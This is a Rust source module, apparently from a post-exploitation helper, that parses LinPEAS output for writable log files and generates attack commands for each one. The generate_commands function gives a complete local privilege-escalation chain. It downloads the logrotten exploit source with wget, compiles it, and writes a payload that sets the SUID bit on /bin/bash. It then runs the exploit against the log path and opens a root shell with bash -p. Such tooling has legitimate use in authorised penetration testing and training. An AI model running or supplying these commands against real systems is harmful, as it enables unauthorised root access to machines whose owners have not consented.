//! Detect logrotate exploitation via writable log files (logrotten) from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

const SKIP_WORDS: [&str; 3] = ["logrotate", "default", "compress"];

fn log_path_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(?:Writable:\s+)?(/[^\s#]+)").unwrap())
}

pub fn parse_logrotate_section(section_text: &str) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    for raw_line in section_text.lines() {
        let line = raw_line.trim();
        let Some(m) = log_path_re().captures(line) else {
            continue;
        };
        let path = m[1].to_string();
        let lower = path.to_lowercase();
        if SKIP_WORDS.iter().any(|w| lower.starts_with(w)) {
            continue;
        }
        if !paths.contains(&path) {
            paths.push(path);
        }
    }
    paths
}

pub fn generate_commands(log_path: &str) -> Vec<String> {
    vec![
        "wget https://raw.githubusercontent.com/whotwagner/logrotten/master/logrotten.c -O /tmp/logrotten.c"
            .to_string(),
        "gcc -o /tmp/logrotten /tmp/logrotten.c".to_string(),
        "echo 'chmod +s /bin/bash' > /tmp/payload".to_string(),
        format!("/tmp/logrotten -p /tmp/payload {log_path}"),
        "# Wait for logrotate to run, then:".to_string(),
        "/bin/bash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_logrotate_section(section_text)
        .into_iter()
        .map(|log_path| Finding {
            log_path: Some(log_path.clone()),
            severity: "HIGH".to_string(),
            ftype: "logrotate".to_string(),
            commands: generate_commands(&log_path),
            ..Default::default()
        })
        .collect()
}
